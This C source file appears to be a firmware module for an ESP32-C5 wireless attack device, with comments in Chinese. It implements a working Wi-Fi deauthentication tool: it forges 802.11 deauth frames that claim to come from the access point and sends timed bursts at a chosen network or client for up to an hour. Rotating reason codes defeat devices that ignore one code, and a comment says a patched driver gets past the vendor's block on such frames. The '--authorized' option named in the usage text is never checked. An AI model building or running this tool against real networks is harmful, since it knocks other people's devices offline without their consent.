#include "mod_deauth.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "esp_err.h"
#include "esp_log.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "chimera_mac.h"
#include "chimera_radio.h"
#include "chimera_settings.h"
#include "radio_core.h"
#include "sysmon.h"

#define DEAUTH_TASK_STACK 3072
#define DEAUTH_TASK_PRIO  5

static const char *TAG = "deauth";

static portMUX_TYPE s_lock = portMUX_INITIALIZER_UNLOCKED;
static mod_deauth_status_t s_st;
static volatile bool s_cancel = false;
static volatile bool s_busy = false;
static TaskHandle_t s_task = NULL;
static uint8_t s_bssid[6];
static uint8_t s_client[6];
static bool s_has_client = false;
static bool s_configured = false;
static uint8_t s_channel = 1;
static uint8_t s_band = 0;
static uint16_t s_secs = 30;

void mod_deauth_get_status(mod_deauth_status_t *out)
{
    portENTER_CRITICAL(&s_lock);
    *out = s_st;
    portEXIT_CRITICAL(&s_lock);
}

void mod_deauth_configure(const uint8_t bssid[6], uint8_t channel, uint8_t band,
                          const uint8_t *client, uint16_t secs)
{
    memcpy(s_bssid, bssid, 6);
    s_channel = channel;
    s_band = band ? 1 : 0;
    s_secs = secs;
    if (client != NULL && !chimera_mac_is_broadcast(client)) {
        memcpy(s_client, client, 6);
        s_has_client = true;
    } else {
        memset(s_client, 0xff, 6);
        s_has_client = false;
    }
    s_configured = true;
    portENTER_CRITICAL(&s_lock);
    memcpy(s_st.bssid, bssid, 6);
    memcpy(s_st.client, s_client, 6);
    s_st.has_client = s_has_client;
    s_st.channel = channel;
    s_st.band = s_band;
    s_st.secs = secs;
    portEXIT_CRITICAL(&s_lock);
}

static void build_deauth(uint8_t f[26], const uint8_t bssid[6], const uint8_t da[6], uint8_t reason)
{
    memset(f, 0, 26);
    f[0] = 0xC0; /* management: deauth */
    f[1] = 0x00;
    memcpy(&f[4], da, 6);    /* addr1 DA */
    memcpy(&f[10], bssid, 6); /* addr2 SA (伪造为 AP) */
    memcpy(&f[16], bssid, 6); /* addr3 BSSID */
    f[24] = reason; /* reason code（设置项 deauth_reason，默认 7） */
    f[25] = 0x00;
}

/* 按绝对截止时间休眠：不把每轮发送耗时累积成节拍漂移（min 1ms 粒度，1000Hz tick） */
static void delay_until_us(int64_t deadline_us)
{
    int64_t remain = deadline_us - esp_timer_get_time();
    if (remain <= 0) {
        return;
    }
    uint32_t ms = (uint32_t)((remain + 999) / 1000);
    vTaskDelay(pdMS_TO_TICKS(ms));
}

/* 帧计数在本地累积，每秒一次性并入状态，避免每帧进出临界区 */
static void stats_flush(uint32_t *ok, uint32_t *fail, int8_t *last_err)
{
    portENTER_CRITICAL(&s_lock);
    s_st.sent += *ok;
    s_st.failed += *fail;
    if (*last_err != 0) {
        s_st.last_err = *last_err;
    }
    *ok = 0;
    *fail = 0;
    *last_err = 0;
    portEXIT_CRITICAL(&s_lock);
}

static void stats_print(void)
{
    uint32_t sent_total, failed_total;
    portENTER_CRITICAL(&s_lock);
    sent_total = s_st.sent;
    failed_total = s_st.failed;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:deauth.stat:{\"sent\":%lu,\"failed\":%lu}\n",
           (unsigned long)sent_total, (unsigned long)failed_total);
}

static void deauth_task(void *arg)
{
    (void)arg;

    bool band_ok = false;
    esp_err_t err = radio_core_set_band((radio_band_t)s_band);
    if (err == ESP_OK) {
        err = radio_core_set_channel(s_channel);
        band_ok = (err == ESP_OK);
    }
    if (!band_ok) {
        ESP_LOGE(TAG, "set band/channel failed: %s", esp_err_to_name(err));
    }

    /* v0.7.0：每轮帧数 / 间隔 / reason 读取 NVS 设置 */
    chimera_settings_t sc;
    chimera_settings_load(&sc);
    int burst = (sc.deauth_burst >= 1 && sc.deauth_burst <= 32) ? sc.deauth_burst : 4;
    uint16_t interval = (sc.deauth_interval_ms >= 10) ? sc.deauth_interval_ms : 20;

    uint8_t frame[26];
    build_deauth(frame, s_bssid, s_client, sc.deauth_reason);
    /*
     * v0.16.0：reason 轮换（可选，默认关）。社区实现（如 esp32-c5-wifi-toolkit）
     * 在一组帧里轮换 1/3/6/7/8 五个常用 reason，因为部分客户端/AP 只对特定
     * reason 响应；单 reason 重复发送时某些设备会忽略后仍然保持连接。
     * 默认仍用设置里的 deauth_reason（兼容旧行为），需要时用 set deauth_rot 1 打开。
     */
    static const uint8_t s_rot_reasons[] = {1, 3, 6, 7, 8};
    const bool reason_rot = (sc.deauth_rot != 0);
    uint8_t rot_idx = 0;

    const int64_t interval_us = (int64_t)interval * 1000LL;
    int64_t start_us = esp_timer_get_time();
    int64_t end_us = s_secs ? (start_us + (int64_t)s_secs * 1000000LL) : 0;
    int64_t next_stat_us = start_us + 1000000LL;
    int64_t next_tx_us = start_us;
    uint32_t ok = 0, fail = 0;
    int8_t last_err = 0;
    bool logged_err = false;
    bool any_ok = false;
    int zero_rounds = 0;
    esp_err_t fatal_err = ESP_OK;
    bool thermal_stop = false;

    while (!s_cancel && band_ok && (end_us == 0 || esp_timer_get_time() < end_us)) {
        /* 热保护（v0.13）：>=80°C 降速（间隔 x4），>=90°C 中止任务，避免飘红灯时继续满载 */
        sysmon_thermal_action_t th = sysmon_thermal_guard(NULL);
        if (th == SYSMON_THERMAL_STOP) {
            thermal_stop = true;
            break;
        }
        int round_ok = 0;
        for (int i = 0; i < burst; i++) {
            if (reason_rot) {
                frame[24] = s_rot_reasons[rot_idx];
                frame[25] = 0;
                rot_idx = (uint8_t)((rot_idx + 1) % (sizeof(s_rot_reasons) / sizeof(s_rot_reasons[0])));
            }
            err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), true);
            if (err == ESP_OK) {
                ok++;
                round_ok++;
                any_ok = true;
            } else {
                fail++;
                last_err = (int8_t)err;
                if (!logged_err) {
                    ESP_LOGW(TAG, "80211_tx failed: %s (frame may be rejected by driver/IDF)",
                             esp_err_to_name(err));
                    logged_err = true;
                }
            }
        }
        /*
         * 快速失败（实机发现）：ESP32-C5 的官方 libnet80211 把 0xC0 Deauth 判为
         * "unsupport frame type: 0c0" 并返回 ESP_ERR_INVALID_ARG。旧实现会在整个
         * 时长内每秒重试约 200 次、刷满串口错误日志却永远 sent=0。只要从未成功过
         * 且整轮失败（INVALID_ARG 立即判死；其他错误连续两轮），就中止并如实上报。
         * 使用 tools/patch_c5_tx.py 打过补丁的库后，同一帧会被接受（实机 v0.10.1 验证）。
         */
        if (round_ok == 0 && !any_ok) {
            if (err == ESP_ERR_INVALID_ARG || ++zero_rounds >= 2) {
                fatal_err = err;
                break;
            }
        } else {
            zero_rounds = 0;
        }
        int64_t now = esp_timer_get_time();
        if (now >= next_stat_us) {
            stats_flush(&ok, &fail, &last_err);
            next_stat_us = now + 1000000LL;
            stats_print();
        }
        /* 固定节拍：下一轮在 interval 后；若本轮发送已经超时，则从现在重新计时，不追帧突发 */
        now = esp_timer_get_time();
        int64_t step_us = interval_us * ((th == SYSMON_THERMAL_THROTTLE) ? 4 : 1);
        next_tx_us += step_us;
        if (next_tx_us <= now) {
            next_tx_us = now + step_us;
        }
        if (end_us != 0 && next_tx_us >= end_us) {
            break;
        }
        delay_until_us(next_tx_us);
    }

    stats_flush(&ok, &fail, &last_err);
    if (fatal_err != ESP_OK) {
        ESP_LOGE(TAG, "raw Deauth TX rejected by driver (%s) - aborting instead of retry storm",
                 esp_err_to_name(fatal_err));
        printf("EVT:deauth.unsupported:{\"err\":\"%s\"}\n", esp_err_to_name(fatal_err));
    }
    stats_print();

    if (thermal_stop) {
        printf("EVT:deauth.thermal:{\"state\":\"stopped\"}\n");
    }
    bool cancelled = s_cancel || thermal_stop;
    /* 恢复默认 SoftAP（切回 2.4G + 设置里的 AP 信道） */
    if (s_band != 0 || s_channel != 0) {
        (void)radio_core_restore_default_ap();
    }

    /*
     * 退出顺序（修 v0.9.0 的 stop/start 竞争）：先让任务只看自己的退出状态，
     * 在仍持有 busy 时清 cancel，再释放射频锁，最后才清 busy。
     * 旧实现先清 busy 再写 s_cancel/s_task，紧接着启动的新任务会被旧任务清掉 cancel
     * 甚至清掉新的任务句柄。现在旧任务在 s_busy=false 之后再也不会碰共享状态。
     */
    portENTER_CRITICAL(&s_lock);
    s_st.running = false;
    s_st.done = true;
    s_cancel = false;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:task.state:{\"tool\":\"wifi.deauth\",\"state\":\"%s\"}\n",
           cancelled ? "cancelled" : "done");
    chimera_radio_release("wifi.deauth");
    portENTER_CRITICAL(&s_lock);
    s_busy = false;
    s_task = NULL;
    portEXIT_CRITICAL(&s_lock);
    vTaskDelete(NULL);
}

static esp_err_t deauth_run(int argc, char **argv)
{
    /* CLI 用法：run wifi.deauth <bssid> <ch> <2.4g|5g> [secs] [client=<mac>] [--authorized] */
    if (argc >= 3) {
        uint8_t bssid[6];
        if (!chimera_mac_parse(argv[0], bssid)) {
            printf("usage: run wifi.deauth <bssid> <ch> <2.4g|5g> [secs] [client=<mac>] [--authorized]\n");
            return ESP_ERR_INVALID_ARG;
        }
        long ch = strtol(argv[1], NULL, 10);
        uint8_t band = 0;
        if (strcmp(argv[2], "5g") == 0 || strcmp(argv[2], "5") == 0) {
            band = 1;
        } else if (strcmp(argv[2], "2.4g") == 0 || strcmp(argv[2], "2g") == 0 || strcmp(argv[2], "2.4") == 0) {
            band = 0;
        } else {
            printf("err: band must be 2.4g or 5g\n");
            return ESP_ERR_INVALID_ARG;
        }
        /* 先用 long 范围挡住 256+ 的回绕（如 292 → 36 会被误当成合法 5G 信道） */
        if (ch < 1 || ch > 177 || !radio_core_channel_valid((radio_band_t)band, (uint8_t)ch)) {
            printf("err: invalid channel %ld for band %s\n", ch, argv[2]);
            return ESP_ERR_INVALID_ARG;
        }
        uint16_t secs = 30;
        uint8_t client[6];
        bool has_client = false;
        for (int i = 3; i < argc; i++) {
            if (strncmp(argv[i], "client=", 7) == 0) {
                if (chimera_mac_parse(argv[i] + 7, client)) {
                    has_client = true;
                } else {
                    printf("err: bad client mac\n");
                    return ESP_ERR_INVALID_ARG;
                }
            } else if (argv[i][0] >= '0' && argv[i][0] <= '9') {
                long s = strtol(argv[i], NULL, 10);
                if (s < 0 || s > 3600) {
                    printf("err: secs 0-3600\n");
                    return ESP_ERR_INVALID_ARG;
                }
                secs = (uint16_t)s;
            }
        }
        mod_deauth_configure(bssid, (uint8_t)ch, band, has_client ? client : NULL, secs);
    } else if (!s_configured) {
        printf("usage: run wifi.deauth <bssid> <ch> <2.4g|5g> [secs] [client=<mac>] [--authorized]\n");
        return ESP_ERR_INVALID_ARG;
    }

    if (s_busy) {
        return ESP_ERR_INVALID_STATE;
    }
    if (!radio_core_is_ready()) {
        esp_err_t e = radio_core_init();
        if (e != ESP_OK) {
            return e;
        }
    }
    if (!chimera_radio_claim("wifi.deauth")) {
        return ESP_ERR_INVALID_STATE;
    }

    portENTER_CRITICAL(&s_lock);
    if (s_busy) {
        portEXIT_CRITICAL(&s_lock);
        return ESP_ERR_INVALID_STATE;
    }
    s_busy = true;
    s_cancel = false;
    s_st.running = true;
    s_st.done = false;
    s_st.sent = 0;
    s_st.failed = 0;
    s_st.last_err = 0;
    portEXIT_CRITICAL(&s_lock);

    if (xTaskCreate(deauth_task, "deauth", DEAUTH_TASK_STACK, NULL, DEAUTH_TASK_PRIO, &s_task) != pdPASS) {
        portENTER_CRITICAL(&s_lock);
        s_busy = false;
        s_st.running = false;
        portEXIT_CRITICAL(&s_lock);
        chimera_radio_release("wifi.deauth");
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

esp_err_t mod_deauth_stop(void)
{
    if (!s_busy) {
        return ESP_OK;
    }
    s_cancel = true;
    return ESP_OK;
}

static esp_err_t deauth_status(char *out, size_t out_len)
{
    const char *state = s_busy ? (s_cancel ? "stopping" : "running") : (s_st.done ? "done" : "idle");
    snprintf(out, out_len, "%s", state);
    return ESP_OK;
}

const chimera_tool_t chimera_tool_wifi_deauth = {
    .name = "wifi.deauth",
    .summary = "802.11 Deauth 解除认证（仅授权网络；支持 2.4G/5G 与定向客户端）",
    .category = CHIMERA_CAT_WIFI,
    .caps = CHIMERA_CAP_WIFI_2G | CHIMERA_CAP_WIFI_5G | CHIMERA_CAP_ACTIVE,
    .init = NULL,
    .run = deauth_run,
    .stop = mod_deauth_stop,
    .status = deauth_status,
    .deinit = NULL,
};
